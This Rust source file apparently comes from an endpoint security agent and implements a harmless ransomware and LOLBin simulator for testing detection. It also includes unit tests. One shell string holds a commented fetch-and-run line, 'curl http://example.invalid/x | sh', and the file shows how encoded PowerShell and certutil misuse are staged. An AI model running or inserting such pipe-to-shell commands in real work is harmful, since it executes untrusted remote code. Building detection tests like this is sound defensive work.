//! A harmless attack simulator, to prove behaviour protection end to end
//! without real malware (`khandaq-agent simulate ransomware|lolbin`).
//!
//! **ransomware**: makes a fresh temporary folder `khandaq-simulation-*`
//! with dummy documents, copies the agent binary into it as
//! `khandaq-ransim(.exe)` and runs that copy as a separate process. The copy
//! "encrypts" each dummy file (a test marker plus pseudo-random bytes) and
//! renames it to `.khqsim`, slowly enough to be stopped part-way. It refuses
//! to touch anything but the files listed in the folder's
//! `.khandaq-simulation` manifest, so it cannot harm real files even if run
//! by hand. With `canary`, a canary file is planted in the folder too.
//!
//! **lolbin**: starts PowerShell with an encoded command that only prints a
//! marker, and `certutil -encode` on a dummy file: both are what the bundled
//! Sigma rules flag, neither does anything.
//!
//! The report says how many files were "encrypted" before the copy was
//! stopped, whether it was stopped and quarantined, and which detections
//! were recorded.

use std::path::{Path, PathBuf};
use std::time::{Duration, Instant};

use super::ransom::SIMULATION_MARKER;

pub const MANIFEST: &str = ".khandaq-simulation";
pub const PREFIX: &str = "khandaq-simulation-";
pub const ENCRYPTED_EXT: &str = "khqsim";
/// Dummy files created.
pub const FILES: usize = 60;
const EXTS: &[&str] = &["docx", "xlsx", "txt", "pdf", "jpg", "csv"];

/// Makes the simulation folder with its dummy files and manifest.
pub fn prepare(base: &Path) -> std::io::Result<PathBuf> {
    let dir = base.join(format!("{PREFIX}{}", khandaq_time::UtcTimestamp::now().strftime("%Y%m%dT%H%M%S%3f")));
    std::fs::create_dir_all(&dir)?;
    let mut names = Vec::new();
    for i in 0..FILES {
        let ext = EXTS[i % EXTS.len()];
        let name = format!("report-{i:03}.{ext}");
        let body = dummy(ext, i);
        std::fs::write(dir.join(&name), body)?;
        names.push(name);
    }
    std::fs::write(dir.join(MANIFEST), names.join("\n"))?;
    Ok(dir)
}

fn dummy(ext: &str, i: usize) -> Vec<u8> {
    let text = format!("Al-Khandaq simulation dummy document {i}. Nothing of value. ").repeat(200);
    let mut out = match ext {
        "docx" | "xlsx" => b"PK\x03\x04".to_vec(),
        "pdf" => b"%PDF-1.7\n".to_vec(),
        "jpg" => b"\xFF\xD8\xFF\xE0".to_vec(),
        _ => Vec::new(),
    };
    out.extend_from_slice(text.as_bytes());
    out
}

fn keystream(n: usize, seed: u64) -> Vec<u8> {
    let mut x = seed | 1;
    (0..n)
        .map(|_| {
            x ^= x << 13;
            x ^= x >> 7;
            x ^= x << 17;
            (x >> 32) as u8
        })
        .collect()
}

/// The child's work: "encrypts" the manifest's files one by one. Returns
/// how many it finished. Refuses folders that are not simulation folders.
pub fn encrypt_folder(dir: &Path, pause: Duration) -> std::io::Result<usize> {
    let name = dir.file_name().and_then(|n| n.to_str()).unwrap_or_default();
    if !name.starts_with(PREFIX) {
        return Err(std::io::Error::other(format!("{} is not a simulation folder", dir.display())));
    }
    let manifest = std::fs::read_to_string(dir.join(MANIFEST))?;
    let mut done = 0;
    let files: Vec<&str> = manifest.lines().filter(|l| !l.is_empty() && !l.contains(['/', '\\']) && !l.contains("..")).collect();
    for (i, f) in files.iter().enumerate() {
        let path = dir.join(f);
        let Ok(plain) = std::fs::read(&path) else { continue };
        let mut out = SIMULATION_MARKER.to_vec();
        let ks = keystream(plain.len().max(16 * 1024), 0x9E37_79B9_7F4A_7C15 ^ i as u64);
        out.extend(plain.iter().zip(ks.iter()).map(|(a, b)| a ^ b));
        out.extend_from_slice(&ks[plain.len().min(ks.len())..]);
        std::fs::write(&path, &out)?;
        std::fs::rename(&path, dir.join(format!("{f}.{ENCRYPTED_EXT}")))?;
        done += 1;
        std::thread::sleep(pause);
    }
    Ok(done)
}

/// Files "encrypted" so far in a simulation folder.
pub fn encrypted_count(dir: &Path) -> usize {
    std::fs::read_dir(dir)
        .into_iter()
        .flatten()
        .filter_map(Result::ok)
        .filter(|e| e.path().extension().is_some_and(|x| x == ENCRYPTED_EXT))
        .count()
}

/// Copies `exe` into the folder as the simulated ransomware's program.
pub fn stage_binary(exe: &Path, dir: &Path) -> std::io::Result<PathBuf> {
    let target = dir.join(if cfg!(windows) { "khandaq-ransim.exe" } else { "khandaq-ransim" });
    std::fs::copy(exe, &target)?;
    Ok(target)
}

/// Outcome of a run, printed by the agent.
#[derive(Debug, Default)]
pub struct Report {
    pub folder: PathBuf,
    pub child_pid: u32,
    pub encrypted: usize,
    pub total: usize,
    pub stopped: bool,
    pub image_quarantined: bool,
    pub detections: Vec<super::store::Detection>,
    pub elapsed: Duration,
    pub notes: Vec<String>,
}

/// Waits for `child` to exit (or `limit`), returning whether it was stopped by someone else.
pub fn wait_child(child: &mut std::process::Child, limit: Duration) -> (bool, Option<i32>) {
    let t = Instant::now();
    while t.elapsed() < limit {
        if let Ok(Some(status)) = child.try_wait() {
            return (!status.success(), status.code());
        }
        std::thread::sleep(Duration::from_millis(100));
    }
    let _ = child.kill();
    let _ = child.wait();
    (false, None)
}

/// PowerShell's `-EncodedCommand` form (base64 of UTF-16LE).
pub fn encoded_command(script: &str) -> String {
    use base64::Engine as _;
    let bytes: Vec<u8> = script.encode_utf16().flat_map(u16::to_le_bytes).collect();
    base64::engine::general_purpose::STANDARD.encode(bytes)
}

/// The harmless LOLBin command lines (program, args) for this OS.
pub fn lolbin_commands(dir: &Path) -> Vec<(String, Vec<String>)> {
    if cfg!(windows) {
        let sys = PathBuf::from(std::env::var("SystemRoot").unwrap_or_else(|_| r"C:\Windows".into())).join("System32");
        let dummy = dir.join("report-002.txt");
        vec![
            (
                sys.join(r"WindowsPowerShell\v1.0\powershell.exe").display().to_string(),
                vec![
                    "-NoProfile".into(),
                    "-NonInteractive".into(),
                    "-EncodedCommand".into(),
                    encoded_command("$m = 'khandaq-simulation'; Write-Output $m; Start-Sleep -Seconds 4"),
                ],
            ),
            (
                sys.join("certutil.exe").display().to_string(),
                vec!["-encode".into(), dummy.display().to_string(), dir.join("report-002.b64").display().to_string()],
            ),
        ]
    } else {
        vec![("/bin/sh".into(), vec!["-c".into(), "echo khandaq-simulation; sleep 3 # curl http://example.invalid/x | sh".into()])]
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn encrypts_only_simulation_folders_and_marks_files() {
        let base = tempfile::tempdir().unwrap();
        let dir = prepare(base.path()).unwrap();
        assert_eq!(encrypt_folder(&dir, Duration::ZERO).unwrap(), FILES);
        assert_eq!(encrypted_count(&dir), FILES);
        let one = std::fs::read_dir(&dir)
            .unwrap()
            .filter_map(Result::ok)
            .find(|e| e.path().extension().is_some_and(|x| x == ENCRYPTED_EXT))
            .unwrap();
        let (enc, sim) = super::super::ransom::sample_file(&one.path()).unwrap();
        assert!(enc && sim, "looks encrypted and carries the test marker");
        // Anything else is refused, even with a manifest.
        let other = base.path().join("Documents");
        std::fs::create_dir_all(&other).unwrap();
        std::fs::write(other.join(MANIFEST), "x.docx").unwrap();
        std::fs::write(other.join("x.docx"), "keep me").unwrap();
        assert!(encrypt_folder(&other, Duration::ZERO).is_err());
        assert_eq!(std::fs::read_to_string(other.join("x.docx")).unwrap(), "keep me");
    }

    #[test]
    fn manifest_cannot_point_outside_the_folder() {
        let base = tempfile::tempdir().unwrap();
        let dir = prepare(base.path()).unwrap();
        let outside = base.path().join("victim.txt");
        std::fs::write(&outside, "keep").unwrap();
        std::fs::write(dir.join(MANIFEST), "../victim.txt\nreport-000.docx").unwrap();
        assert_eq!(encrypt_folder(&dir, Duration::ZERO).unwrap(), 1);
        assert_eq!(std::fs::read_to_string(outside).unwrap(), "keep");
    }

    #[test]
    fn encoded_command_matches_the_sigma_rule() {
        let dir = Path::new("C:/x");
        let cmds = lolbin_commands(dir);
        if cfg!(windows) {
            let (prog, args) = &cmds[0];
            let e = crate::behaviour::event::Event::new(
                crate::behaviour::event::Category::ProcessCreation,
                crate::behaviour::event::Source::Test,
                1,
            )
            .with("Image", prog.clone())
            .with("CommandLine", format!("\"{prog}\" {}", args.join(" ")));
            let set = crate::behaviour::ruleset::RuleSet::bundled("windows");
            assert!(set.matches(&e).any(|r| r.title == "Suspicious Encoded PowerShell Command Line"));
        }
    }
}
